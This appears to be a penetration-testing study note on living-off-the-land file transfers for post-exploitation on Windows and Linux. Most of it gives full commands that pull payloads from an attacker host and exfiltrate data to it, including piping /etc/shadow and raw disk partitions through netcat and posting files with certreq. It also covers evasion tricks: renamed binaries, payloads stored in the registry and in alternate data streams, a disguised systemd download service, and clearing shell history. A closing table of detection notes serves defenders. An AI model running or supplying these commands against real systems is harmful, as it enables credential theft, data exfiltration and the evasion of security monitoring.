# Living off the Land (LOL) File Transfers — Post-Exploitation Data Exfiltration & Staging
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ FT_HUB]]

> [!TLDR]
> **WHEN:** Standard file transfer tools are blocked, monitored, or missing, but you need to stage tools or exfiltrate data.
>
> **FLOW:** ENUMERATE BINARIES → SELECT LOLBIN (LOLBAS/GTFOBins) → EXECUTE TRANSFER → VERIFY → CLEANUP
>
> **PRIMARY CHECKS:** `where certutil bitsadmin` (Win) / `which wget curl openssl nc` (Linux) → Egress port testing
>
> **GOAL:** Leverage legitimate, cryptographically signed, native OS binaries to perform file transfers, bypassing application whitelisting, EDR heuristics, and network restrictions.

---

## 🎯 OBJECTIVE

Exploit the inherent trust placed in native operating system utilities (LOLBAS on Windows, GTFOBins on Linux) to download payloads or exfiltrate sensitive data. By abusing the intended or unintended capabilities of these signed binaries, attackers can evade signature-based detection and application control policies that block known malicious tools like custom Netcat or PowerShell download cradles.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Linux: Quick binary availability check
which wget curl nc openssl base64 python perl ruby xxd tar dd

# Windows: Quick binary availability check
where certutil bitsadmin powershell wmic certreq expand esentutl
```

## Manual

### Network Egress Testing
```bash
# Linux: Test outbound connectivity
timeout 2 bash -c 'echo > /dev/tcp/172.16.5.200/80' && echo "Port 80 OPEN"
curl -I http://172.16.5.200:8000/

# Windows: Test outbound connectivity
Test-NetConnection -ComputerName 172.16.5.200 -Port 80
```

### Capability Enumeration
```bash
# Check binary versions and specific flags (e.g., certreq -Post)
certreq.exe /?
bitsadmin /?
openssl version
```

> [!CHECK]  
> **Selection Criteria:**
> - **Windows:** Is AMSI blocking `certutil`? Try `bitsadmin` or `certreq`. Is SMB blocked? Try HTTP POST via `certreq` or WebDAV via `expand`/`esentutl`.
> - **Linux:** Is `curl`/`wget` missing or monitored? Fall back to `openssl s_client`, `tar | nc`, or `xxd` hex encoding.
> - **Evasion:** Can the binary be copied and renamed to bypass simple command-line name matching?

---

# 🧭 02 — DECISION TREE

```text
                     FILE TRANSFER REQUIRED
                          │
                          ▼
                 What is the target OS?
                    │           │
                 WINDOWS        LINUX
                    │           │
                    ▼           ▼
              Consult LOLBAS   Consult GTFOBins
                    │           │
                    └─────┬─────┘
                          ▼
                 What network protocol is allowed?
                    │
        ┌───────────┼───────────┐
        ▼           ▼           ▼
     HTTP/HTTPS     SMB/WebDAV   Raw TCP / SSL
        │           │           │
        ▼           ▼           ▼
   certutil,     expand,      openssl,
   bitsadmin,    esentutl,    nc, socat,
   certreq       xcopy        tar, dd
        │           │           │
        └─────┬─────┴─────┬─────┘
              ▼           ▼
         Is binary      Is binary blocked 
         blocked by     by name matching?
         AMSI/EDR?             │
              │               YES
             YES               │
              │               ▼
              ▼          Copy & Rename Binary
         Try Alternate        │
         LOLBIN               │
              │               │
              └───────┬───────┘
                      ▼
                 Execute Transfer
                      │
                      ▼
                 Verify & Cleanup
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Windows LOLBAS (HTTP/S & SMB)

> [!WHEN]  
> Standard PowerShell downloads are blocked or monitored, but native Windows utilities are available.

### DOWNLOAD (Tool Staging)

```cmd
:: Method A: Bitsadmin (Reliable, supports resume)
bitsadmin /transfer wcb /priority foreground http://172.16.5.200/nc.exe C:\Users\Public\nc.exe

:: Method B: Certutil (Bypasses some basic filters, but often AMSI-flagged)
certutil.exe -urlcache -split -f http://172.16.5.200/nc.exe C:\Users\Public\nc.exe

:: Method C: WebDAV/SMB Utilities (If port 445/80 is open to attacker WebDAV)
expand.exe \\webdav\folder\file.cab C:\ADS\file.cab
esentutl.exe /y \\live.sysinternals.com\tools\adrestore.exe /d C:\temp\adrestore.exe /o
xcopy \\webdavserver\webdav\nc.exe C:\ADS\nc.exe
```

### UPLOAD (Data Exfiltration)

```cmd
:: Method A: CertReq (HTTP POST upload - highly effective for egress)
:: Attacker: nc -lvnp 8000
:: Target:
certreq.exe -Post -config http://172.16.5.200:8000/ C:\Windows\win.ini

:: Method B: Makecab (Compress and move via UNC)
makecab \\webdavserver\webdav\nc.exe \\webdavserver\webdav\nc.cab
```

---

## Attack Vector 2 — Linux GTFOBins (HTTP/S, Raw TCP, SSL)

> [!WHEN]  
> Standard tools are missing, restricted by shell, or heavily monitored by EDR/auditd.

### DOWNLOAD (Tool Staging)

```bash
# Method A: OpenSSL (Encrypted, bypasses HTTP inspection)
# Attacker: openssl s_server -quiet -accept 80 -cert cert.pem -key key.pem < LinEnum.sh
# Target:
openssl s_client -connect 172.16.5.200:80 -quiet > LinEnum.sh

# Method B: Curl / Wget (If available)
curl -k -o /tmp/payload.sh https://172.16.5.200/payload.sh
wget --no-check-certificate http://172.16.5.200:8000/payload.sh

# Method C: Tar + Netcat (Stream transfer, no disk write of archive)
# Attacker: tar czf - /path/to/exfil | nc -l -p 8000
# Target:
nc 172.16.5.200 8000 | tar xzf - -C /tmp/
```

### UPLOAD (Data Exfiltration)

```bash
# Method A: Base64 + Netcat (Bypasses binary file inspection)
# Target:
base64 /etc/shadow | nc 172.16.5.200 8000
# Attacker:
nc -l -p 8000 | base64 -d > shadow_copy

# Method B: DD (Raw disk/partition exfiltration)
# Target:
dd if=/dev/sda1 | nc 172.16.5.200 8000
# Attacker:
nc -l -p 8000 | dd of=/tmp/disk.img
```

---

## Attack Vector 3 — Advanced Evasion & Persistence

> [!WHEN]  
> Direct network transfers are heavily monitored, requiring indirect storage or execution methods.

### Windows: Registry & Alternate Data Streams (ADS)
```cmd
:: Store base64 payload in Registry
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion" /v "Update" /t REG_SZ /d "base64_data..."

:: Retrieve and decode
reg query "HKCU\Software\Microsoft\Windows\CurrentVersion" /v "Update" | findstr "Update" > tmp.b64
certutil -decode tmp.b64 decoded_payload.exe

:: Hide file in ADS
type nc.exe > legitimate_file.txt:nc.exe
:: Retrieve
expand legitimate_file.txt:nc.exe nc_recovered.exe
```

### Windows: WMI & MSBuild
```powershell
# WMI Download
$wmi = [WMIClass]"Win32_Process"
$wmi.Create("powershell.exe -c `"(New-Object Net.WebClient).DownloadFile('http://172.16.5.25/nc.exe','C:\temp\nc.exe')`"")
```
```xml
<!-- MSBuild Download (Save as build.xml) -->
<Project ToolsVersion="4.0" xmlns="http://schemas.microsoft.com/developer/msbuild/2003">
  <Target Name="Download">
    <Exec Command="powershell.exe -c (New-Object Net.WebClient).DownloadFile('http://172.16.5.25/nc.exe','C:\temp\nc.exe')" />
  </Target>
</Project>
```
```cmd
msbuild.exe build.xml
```

### Linux: Systemd Service
```bash
# Create hidden download service
cat > /tmp/.update.service << 'EOF'
[Unit]
Description=System Update Service
[Service]
Type=oneshot
ExecStart=/bin/bash -c 'curl -s -o /tmp/.payload http://172.16.5.200/payload'
[Install]
WantedBy=multi-user.target
EOF
systemctl --user daemon-reload && systemctl --user start .update.service
```

---

# 🧪 04 — VERIFICATION

> [!WARNING]  
> Always verify that the transferred file is intact and not corrupted by the transfer method (especially Base64 or ADS extraction).

### Hash Verification
```bash
# Windows
Get-FileHash C:\Users\Public\nc.exe -Algorithm MD5

# Linux
md5sum /tmp/payload.sh
```

### Content Verification
```bash
# Verify Base64 decoded correctly
head -n 5 /tmp/decoded_file

# Verify ADS extraction
fc /b legitimate_file.txt:nc.exe nc_recovered.exe
```

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Remove all transferred files, renamed binaries, and registry/ADS artifacts to maintain operational security.

### Windows Cleanup
```cmd
:: Delete transferred files
del C:\Users\Public\nc.exe
del C:\temp\decoded_payload.exe

:: Clean Registry
reg delete "HKCU\Software\Microsoft\Windows\CurrentVersion" /v "Update" /f

:: Remove renamed binaries
del C:\temp\update.exe
```

### Linux Cleanup
```bash
# Delete transferred files and renamed binaries
rm -f /tmp/payload.sh /tmp/systemupdate /tmp/.payload

# Clear bash history
history -c && history -w
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
LOL FILE TRANSFERS
│
├── Standard tools blocked?
│      └── YES → Consult LOLBAS (Win) or GTFOBins (Linux)
│
├── Windows HTTP Download needed?
│      └── YES → bitsadmin / certutil / certreq -Post
│
├── Windows SMB/WebDAV available?
│      └── YES → expand / esentutl / xcopy / makecab
│
├── Linux HTTP blocked, but TCP open?
│      └── YES → openssl s_client/s_server OR tar | nc
│
├── Binary blocked by name?
│      └── YES → cp certutil.exe update.exe && run update.exe
│
└── Transfer complete?
       └── YES → Verify Hash → Delete artifacts → Clear history
```

---

# ⚡ 07 — QUICK REFERENCE

|Goal|OS|Command|
|---|---|---|
|HTTP Download|Win|`bitsadmin /transfer wcb http://IP/file C:\temp\file`|
|HTTP Download|Win|`certutil -urlcache -split -f http://IP/file C:\temp\file`|
|HTTP POST Upload|Win|`certreq -Post -config http://IP:8000/ C:\file`|
|WebDAV Download|Win|`expand \\webdav\file.cab C:\temp\file.cab`|
|SSL Download|Linux|`openssl s_client -connect IP:80 -quiet > file`|
|Stream Exfiltration|Linux|`tar czf - /etc/ \| nc IP 8000`|
|Base64 Exfiltration|Linux|`base64 /etc/shadow \| nc IP 8000`|
|Raw Disk Exfil|Linux|`dd if=/dev/sda1 \| nc IP 8000`|
|Hide in ADS|Win|`type file.exe > legit.txt:file.exe`|
|Bypass Name Filter|Win/Linux|`copy certutil.exe update.exe` then run `update.exe`|

---

# 🛡️ 08 — DEFENSIVE NOTES

|Attack Vector|Detection|Mitigation|
|---|---|---|
|LOLBAS Abuse|Sysmon Event ID 1 (Process Creation) with suspicious CLI args (e.g., `certutil.*urlcache`)|Implement Application Control (WDAC/AppLocker); monitor for anomalous LOLBIN execution|
|Renamed Binaries|Sysmon Event ID 1 showing unsigned/unexpected paths executing known LOLBIN behaviors|Enforce execution only from trusted directories (`C:\Windows\System32`)|
|Network Exfiltration|IDS/IPS detecting unusual HTTP POSTs (CertReq) or raw TCP streams on non-standard ports|Egress filtering; block outbound SMB/WebDAV to untrusted IPs; SSL inspection|
|ADS/Registry Storage|Sysmon Event ID 13 (Registry) or File Creation with `:$DATA` streams|Monitor for Alternate Data Stream creation; audit sensitive registry keys|
|WMI/MSBuild Abuse|Event ID 4688 showing `wmiprvse.exe` spawning `powershell.exe` or `msbuild.exe` network activity|Restrict WMI execution rights; monitor MSBuild for network connections|

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **The vulnerability is not "the binary exists."**
> 
> The vulnerability is **the implicit trust the operating system and security controls place in native, signed utilities, allowing their legitimate capabilities to be chained for malicious file transfer and execution.**

> [!TLDR]  
> **1. Enumerate available LOLBins → 2. Check egress protocols → 3. Select optimal LOLBIN (LOLBAS/GTFOBins) → 4. Execute transfer (rename if blocked by name) → 5. Verify integrity → 6. Clean up artifacts.**

> [!WARNING]  
> **AMSI and EDR solutions increasingly flag known malicious LOLBIN usage patterns** (e.g., `certutil -urlcache`). If a primary LOLBIN is blocked, immediately pivot to a secondary option (e.g., from `certutil` to `bitsadmin` or `certreq`), or employ renaming/copying to bypass simple command-line string matching. Always verify the transferred file's hash before execution.

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ FT_HUB]]  ·  Manual home → [[README]]

